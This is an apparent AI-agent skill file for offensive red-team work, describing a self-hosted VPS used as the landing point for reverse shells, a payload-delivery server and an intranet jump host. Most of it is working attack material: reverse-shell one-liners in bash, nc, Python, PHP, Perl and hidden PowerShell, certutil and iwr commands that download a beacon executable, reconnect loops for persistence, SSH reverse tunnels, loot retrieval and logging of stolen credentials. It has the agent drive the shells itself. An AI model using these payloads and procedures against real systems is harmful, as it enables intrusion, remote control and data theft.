---
name: vps-reverse-shell
description: "Use a self-hosted VPS (<YOUR_VPS_IP>, SSH key login) for reverse shell landing and relay: listeners on 9000-9999, driving non-interactive sessions, payload delivery, reverse tunnels"
whenToUse: "The target cannot call back to this machine / a fixed public listener port is needed / a long-lived jump host is needed / the agent must push commands into a reverse shell itself"
role: exploit
enabled: true
---

# VPS relay and reverse shells (<YOUR_VPS_IP>)

A self-hosted public VPS serves as **the reverse shell landing end + payload delivery point + intranet relay jump host**. The target only needs internet access;
point its shell at ports 9000-9999 on the VPS, and the agent pushes commands and reads output **non-interactively** through tmux sessions.

## When to use / when not to

| Scenario | Choice |
| --- | --- |
| The target can reach this machine directly (same segment, or a public IP) | Listen locally; **no** VPS needed |
| The target only has outbound access and this machine is behind NAT | Use the VPS; this is the main scenario |
| The target is a cloud host/container with restricted egress but 80/443 allowed | Use the VPS 9000-9999 range (if restricted, use 443/80-style ports, see troubleshooting) |
| Only one command needs to run and return a result | Prefer the HTTP channel of a web vulnerability/RCE; it is more stable and quieter than a reverse shell |

## Assets and credentials

```
Host    : <YOUR_VPS_IP> (Tencent Cloud, Ubuntu 24.04, 2C2G, hostname <VPS_HOSTNAME>)
User    : ubuntu (passwordless sudo)
Key     : ~/.dsh/redteam/toolkit/vps/id_rsa          <- mode 600; never copy into a repository or chat
Ports   : 9000-9999                                   <- the cloud security group only opens this range
Scripts : ~/.dsh/redteam/toolkit/vps/vps.sh
```

**Key discipline**: the private key lives only at the path above. Under no circumstances write the key contents into skill files, reports, repositories or conversations.

Long-term occupied ports: **9001 / 9007 / 9009 (plus other ad-hoc services such as 9008)**, and tmux sessions `cap / sh / up / www`.
**These are not part of this engagement; do not kill and do not overwrite them.**

## Quick start

```bash
VPS=~/.dsh/redteam/toolkit/vps/vps.sh

$VPS status                 # VPS status, free ports, existing sessions
$VPS listen                 # automatically pick a free port and start listening (or $VPS listen 9000)
# -> once you have the port, trigger the reverse command through a vulnerability on the target (next section)
$VPS send 9000 'id; uname -a'      # after the target reconnects, push commands
$VPS read 9000 60                  # read the output back
$VPS kill 9000                     # always clean up when done
```

`listen` uses tmux + rlwrap + an **automatic re-listen loop**: when the connection drops it listens again, which suits repeated triggering.

## Tool usage (vps.sh)

| Subcommand | Effect |
| --- | --- |
| `status` | VPS identity, OS, tool readiness, 9000-9999 occupancy, tmux sessions |
| `port` | Return one free port inside 9000-9999 |
| `listen [port]` | Start a persistent listener (auto-select the port when omitted) and print the target-side command template |
| `sessions` | List the tmux sessions on the VPS |
| `send <port> '<cmd>'` | **Push a command into an already-connected reverse shell** (the agent's main entry) |
| `read <port> [lines]` | Read back the recent output of that session (default 200 lines) |
| `watch <port>` | Continuously refresh the output (for humans) |
| `attach <port>` | Take over the session with local tmux (for humans; exit with `Ctrl-B D`) |
| `kill <port>` | Close the listener + clean up the session + release the port |
| `serve [port] [dir]` | Start an HTTP service on the VPS so the target can download payloads (default 9008) |
| `push <local> [remote]` | Upload a file to the VPS |
| `get <remote> [local]` | Fetch a file from the VPS (pull target artifacts back) |
| `sh '<command>'` | Run an arbitrary command directly on the VPS |

Environment variables can override: `VPS_HOST`, `VPS_KEY`.

## Target-side reverse payloads (replace the port with the one you are listening on)

```bash
# Bash (most common)
bash -c 'bash -i >& /dev/tcp/<YOUR_VPS_IP>/9000 0>&1'
bash -c 'exec bash -i &>/dev/tcp/<YOUR_VPS_IP>/9000 <&1'

# nc family (versions that have -e)
nc <YOUR_VPS_IP> 9000 -e /bin/bash
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc <YOUR_VPS_IP> 9000 > /tmp/f

# Python (fallback when nc is absent; works on python2/3)
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<YOUR_VPS_IP>",9000));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/bash","-i"])'

# PHP (common after getshell on the web side)
php -r '$s=fsockopen("<YOUR_VPS_IP>",9000);exec("/bin/bash -i <&3 >&3 2>&3");'

# Perl
perl -e 'use Socket;$i="<YOUR_VPS_IP>";$p=9000;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'

# Windows PowerShell
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('<YOUR_VPS_IP>',9000);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}"
```

**URL encoding**: when going through a web vulnerability (command injection/RCE), URL-encode the whole payload before passing it, so `&` and `>` are not truncated.

## Session upgrade and stabilization

A shell from bare `nc` has no TTY: `sudo`, `su`, `vi` and `top` misbehave. Upgrade it:

```bash
# Run on the target (python3 has the highest install rate)
python3 -c 'import pty;pty.spawn("/bin/bash")'
# or
script -qc /bin/bash /dev/null
```

```bash
# Local side (after attach), make Ctrl-C/arrow keys work
# Inside the reverse shell, in order: Ctrl-Z
stty raw -echo; fg
# Press Enter twice, then
export TERM=xterm; export SHELL=/bin/bash; stty rows 40 cols 160
```

**More robust option: a full-TTY socat listener** (socat is installed on the VPS):

```bash
$VPS sh "tmux new-session -d -s rt-pty -t '' 'socat file:\`tty\`,raw,echo=0 tcp-listen:9000,reuseaddr'"
# Target side
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:<YOUR_VPS_IP>:9000
```

Automatic reconnect after drops (a loop on the target):

```bash
while true; do bash -c 'bash -i >& /dev/tcp/<YOUR_VPS_IP>/9000 0>&1'; sleep 10; done &
```

## Payload delivery (the VPS as a file relay)

```bash
$VPS serve 9100 ~/rt/payloads        # start an HTTP service on the VPS
$VPS push ./suo5 /home/ubuntu/rt/payloads/
# Target side (Linux)
curl -O http://<YOUR_VPS_IP>:9100/suo5  or  wget http://<YOUR_VPS_IP>:9100/suo5
# Target side (Windows)
certutil -urlcache -split -f http://<YOUR_VPS_IP>:9100/beacon.exe C:\Windows\Temp\a.exe
powershell -c "iwr http://<YOUR_VPS_IP>:9100/beacon.exe -OutFile C:\Windows\Temp\a.exe"
```

**Retrieve loot**: `$VPS get /home/ubuntu/rt/loot/dump.zip ~/.dsh/redteam/engagements/<TARGET>/runs/`

## Reverse tunnels and relay

When the target sits inside an intranet this machine cannot reach, use the VPS as the jump host:

```bash
# Reverse tunnel: VPS:9200 -> target intranet 10.0.0.5:8080 (run on the target)
ssh -R 9200:10.0.0.5:8080 -N -f -o StrictHostKeyChecking=no -i <KEY_ON_TARGET> ubuntu@<YOUR_VPS_IP>
# Then reach it from this machine through the VPS: ssh -L 8080:127.0.0.1:9200 ubuntu@<YOUR_VPS_IP>

# socat port forwarding (on the VPS)
$VPS sh "tmux new-session -d -s fwd-9200 'socat TCP-LISTEN:9200,reuseaddr,fork TCP:10.0.0.5:8080'"
```

For WebShell scenarios pair this with the `suo5-tunnel` skill: keep the suo5 client local, transfer the server side to the target, and route the tunnel egress through the VPS for stability.

## Discipline (must be followed)

1. **Port discipline**: only use 9000-9999; confirm the port is free with `$VPS port` or `$VPS status` before listening; **never occupy or kill 9001, 9007, 9009 or the `cap/sh/up/www` sessions**.
2. **Always run `$VPS kill <port>` when done**; do not leave bare listeners behind (they waste resources and leave traces).
3. **Persist credentials, keep nothing on the VPS**: write passwords/hashes captured on the target into the local asset database with `redteam_credential_add` (plaintext `secret_value`), and keep artifacts in the local `runs/`; **do not store credentials in the VPS home directory**.
4. **The VPS IP is visible to the target**: it is infrastructure for this engagement, so do not leave any personal information beyond it on the target.
5. **Persistence**: record every successfully obtained shell with `redteam_access_add` (host/account/method/privilege/session reference), every credential with `redteam_credential_add`, and archive attack scripts with `redteam_attack_file_add`.
6. **Every command sent with `send` must have retrievable evidence in `read` output**; redirect important output to a file first and `get` it back, so the tmux scrollback buffer is not flushed away.

## Troubleshooting

| Symptom | Handling |
| --- | --- |
| Target cannot connect back | First confirm the listener really runs: `$VPS sessions` + `$VPS sh "ss -ltnp \| grep <port>"`; then confirm the target has egress (`curl -s http://<YOUR_VPS_IP>:<port>` on the target: a connection result means the port is reachable) |
| Port outside the range / need another port | The cloud security group only opens 9000-9999; anything outside fails |
| Repeated disconnects | Add a `while true` reconnect loop on the target, or use the full-TTY socat setup |
| Output arrives but commands do not run | The payload was truncated by URL handling (`&`/`>`); URL-encode the whole payload |
| Garbled non-ASCII output | Run `export LANG=C.UTF-8` on the target, or before `read` run `tmux set -t rt-<port> utf8 on` |
| No TTY, `sudo` errors out | Upgrade the PTY (see above) |
| Local port probe says "everything is reachable" | The local gateway answers SYN-ACK on any port, so **local `nc -z` cannot judge VPS port reachability**; verify from an external node or from the target itself |

## Relationship to other skills

- `suo5-tunnel`: WebShell -> SOCKS5 tunnel, whose egress can go through this VPS
- `webshell-toolkit`: Behinder/Godzilla/AntSword, managing a WebShell once obtained
- `cn-proxy-pool`: stack a proxy on top when a domestic egress IP is needed (do not change the local network configuration)
- `active-scan` / `fofa-recon`: continue mapping once the intranet is reachable
